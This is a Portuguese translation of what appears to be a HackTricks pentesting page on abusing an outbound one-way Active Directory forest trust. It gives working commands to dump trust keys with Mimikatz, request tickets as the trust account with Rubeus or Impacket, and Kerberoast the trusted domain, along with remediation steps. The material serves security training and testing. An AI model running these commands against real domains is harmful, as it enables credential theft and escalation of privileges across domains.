# <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Domínio de floresta externa — unidirecional (de saída)

{{#include ../../banners/hacktricks-training.md}}

Neste cenário, **seu domínio** está **confiando** alguns **privilégios** a principais de um **domínio/floresta diferente**.

## <span class="translation-source-anchor" id="enumeration"></span>Enumeração

### <span class="translation-source-anchor" id="outbound-trust"></span>Relação de confiança de saída

```bash
# Notice Outbound trust
Get-DomainTrust
SourceName      : root.local
TargetName      : ext.local
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM

# Lets find the current domain group giving permissions to the external domain
Get-DomainForeignGroupMember
GroupDomain             : root.local
GroupName               : External Users
GroupDistinguishedName  : CN=External Users,CN=Users,DC=DOMAIN,DC=LOCAL
MemberDomain            : root.io
MemberName              : S-1-5-21-1028541967-2937615241-1935644758-1115
MemberDistinguishedName : CN=S-1-5-21-1028541967-2937615241-1935644758-1115,CN=ForeignSecurityPrincipals,DC=DOMAIN,DC=LOCAL
## Note how the members aren't from the current domain (ConvertFrom-SID won't work)
```

Se você tiver o módulo AD disponível, inspecione também diretamente o **Objeto de Domínio Confiável (TDO)** . Isso fornece os dados brutos de confiança respaldados por LDAP de que você precisará mais tarde para decidir se o caminho mais simples é o **abuso de FSP/grupo** ou o **abuso da conta de confiança**:

```powershell
# Enumerate the TDO created for the foreign forest/domain
Get-ADObject -LDAPFilter '(objectClass=trustedDomain)' -SearchBase "CN=System,$((Get-ADDomain).DistinguishedName)" -Properties trustDirection,trustType,trustAttributes,flatName,securityIdentifier,whenCreated,whenChanged |
  Select Name,flatName,trustDirection,trustType,trustAttributes,securityIdentifier,whenCreated,whenChanged

# Fast trust hygiene check from the outbound side
Get-ADTrust -Identity ext.local -Properties ForestTransitive,SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation
```

Você também deve enumerar onde os principais estrangeiros de `CN=ForeignSecurityPrincipals` receberam acesso de fato. Os alvos mais comuns são:

- **Administrador local** em um servidor/DC do seu domínio atual
- Participação em um **grupo de domínio personalizado** que tenha ACLs sobre usuários/computadores/GPOs
- Direitos para modificar **objetos de computador**, o que pode levar posteriormente a [RBCD](resource-based-constrained-delegation.md), se a configuração de confiança permitir

## <span class="translation-source-anchor" id="trust-account-attack"></span>Ataque à conta de confiança

Quando uma relação de confiança unidirecional é criada do domínio/floresta **B** para o domínio/floresta **A** (**B confia em A**), uma **conta de confiança** para **B** é criada em **A**. Na perspectiva da relação de confiança de saída de **A**, isso é útil porque, se você comprometer posteriormente **B** (o lado confiante), poderá extrair o segredo da relação de confiança e autenticar-se novamente em **A** como `B$`.<sup>[[1]](#references)</sup>

O aspecto fundamental a entender aqui é que a senha e o material Kerberos dessa conta de confiança podem ser extraídos de um Controlador de Domínio no domínio **confiante** usando:<sup>[[1]](#references)</sup>

```bash
Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
```

Isso funciona porque a conta de confiança criada no domínio **confiado** é um principal habilitado que acaba recebendo os direitos básicos de um usuário de domínio comum naquele domínio. Isso muitas vezes é suficiente para começar a enumerar o LDAP, solicitar tíquetes e encontrar o próximo caminho de escalonamento.<sup>[[1]](#references)</sup>

Em um cenário no qual `ext.local` é o domínio **confiante** e `root.local` é o domínio **confiado** , uma conta de usuário chamada `EXT$` é criada em `root.local`. A extração das chaves de confiança de `ext.local` revela credenciais que podem ser usadas como `root.local\EXT$` em `root.local`:<sup>[[1]](#references)</sup>

```bash
lsadump::trust /patch
```

Em seguida, use a chave **RC4** extraída para autenticar-se como `root.local\EXT$` em `root.local`:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /user:EXT$ /domain:root.local /rc4:<RC4> /dc:dc.root.local /ptt
```

Depois, enumere o domínio confiado como esse principal, por exemplo, fazendo Kerberoasting de um SPN de alto valor em `root.local`:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe kerberoast /user:svc_sql /domain:root.local /dc:dc.root.local
```

### <span class="translation-source-anchor" id="from-linux"></span>No Linux

Se você recuperou a chave **RC4** da conta de confiança, a mesma abordagem funciona no Linux com o Impacket:

```bash
python getTGT.py -dc-ip dc.root.local root.local/EXT\$ -hashes :<RC4>
export KRB5CCNAME=EXT\$.ccache

# Kerberoast from the trusted domain as the trust account
GetUserSPNs.py -request -k -no-pass -dc-ip dc.root.local root.local/EXT\$ -outputfile root_spns.kerberoast

# Or reduce noise and request only one user
GetUserSPNs.py -request-user svc_sql -k -no-pass -dc-ip dc.root.local root.local/EXT\$
```

Se **RC4** não for aceito, recorra à **senha em texto simples** recuperada (ou às chaves **AES** derivadas) e reutilize os fluxos de trabalho habituais de [Over-Pass-the-Hash / Pass-the-Key](over-pass-the-hash-pass-the-key.md) e [Kerberoast](kerberoast.md) a partir desse ponto de apoio.

### <span class="translation-source-anchor" id="key-material-gotchas"></span>Armadilhas relacionadas ao material de chave

Não confunda **chaves de confiança** com **credenciais da conta de confiança**:<sup>[[1]](#references)</sup>

- Em uma relação de confiança unidirecional, ambos os lados armazenam um **TDO**, mas a conta de usuário **`EXT$` só existe no domínio confiável**.
- A senha atual da conta de confiança é refletida no segredo de confiança do TDO (`NewPassword` / chave de confiança atual).
- A chave de confiança **RC4** é o artefato mais fácil de reutilizar com `asktgt` como a conta de confiança; nas configurações padrão, esse costuma ser o tipo de criptografia funcional, pois a conta de confiança geralmente tem um valor `msDS-SupportedEncryptionTypes` vazio.
- Se você estiver pensando em termos de **chaves de confiança AES**, lembre-se de que elas não são intercambiáveis com as chaves AES da conta de confiança, pois os sais são diferentes.

Portanto, para a técnica descrita nesta página, prefira o material **RC4** extraído ou a senha em **texto simples** recuperada.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="gathering-cleartext-trust-password"></span>Obtendo a senha de confiança em texto simples

No fluxo anterior, foi usado o hash de confiança em vez da **senha em texto simples** (que também é **extraída pelo mimikatz**).<sup>[[1]](#references)</sup>

A senha em texto simples pode ser obtida convertendo a saída \[ CLEAR ] do mimikatz de hexadecimal e removendo os bytes nulos `\x00`:<sup>[[1]](#references)</sup>

![Ataque à conta de confiança - Obtendo a senha de confiança em texto simples: A senha em texto simples pode ser obtida convertendo a saída ( CLEAR ) do mimikatz de hexadecimal e removendo os bytes nulos...](<../../images/image (938).png>)

Às vezes, ao criar uma relação de confiança, o usuário precisa digitar uma senha para essa relação. Nesta demonstração, a chave é a senha de confiança original e, portanto, é legível por humanos. À medida que a chave é alternada (padrão: a cada 30 dias), o texto simples geralmente deixa de ser legível por humanos, mas ainda pode ser usado tecnicamente.<sup>[[1]](#references)</sup>

A senha em texto simples pode ser usada para realizar a autenticação normal como a conta de confiança, em vez de solicitar um TGT com a chave secreta Kerberos da conta de confiança. Aqui, consultando `root.local` a partir de `ext.local` para encontrar membros de `Domain Admins`:<sup>[[1]](#references)</sup>

![Ataque à conta de confiança - Obtendo a senha de confiança em texto simples: A senha em texto simples pode ser usada para realizar a autenticação normal como a conta de confiança, em vez de solicitar um TGT...](<../../images/image (792).png>)

### <span class="translation-source-anchor" id="practical-limitations"></span>Limitações práticas

> [!WARNING]
> Contas de confiança são entidades principais pouco práticas. Logons interativos, como **RUNAS / console / RDP** , não são o caminho esperado nesse caso, e as tentativas de autenticação **NTLM** podem falhar com `STATUS_NOLOGON_INTERDOMAIN_TRUST_ACCOUNT`. Prefira **logons de rede Kerberos** (`asktgt`, LDAP, CIFS, Kerberoast).<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="persistence--cleanup-note"></span>Observação sobre persistência / limpeza

Se os defensores perceberem que o domínio que confia foi comprometido, eles deverão alternar o segredo de confiança em **ambos os lados** com `netdom trust ... /resetOneSide ...`. Do ponto de vista do operador, isso importa porque uma **redefinição manual invalida imediatamente o material de confiança antigo**, enquanto a rotação normal da senha de confiança mantém os valores atual e anterior durante a transição.<sup>[[2]](#references)</sup>

```bash
# Run once from the trusted side
netdom trust root.local /domain:ext.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*

# Run once from the trusting side
netdom trust ext.local /domain:root.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*
```

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [O filtro SID como limite de segurança entre domínios? (Parte 7) – Ataque à conta de confiança – do domínio que confia ao domínio confiável](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-7)
- [2] [Recuperação de floresta do AD – Redefinindo uma senha de confiança](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-trust)

{{#include ../../banners/hacktricks-training.md}}
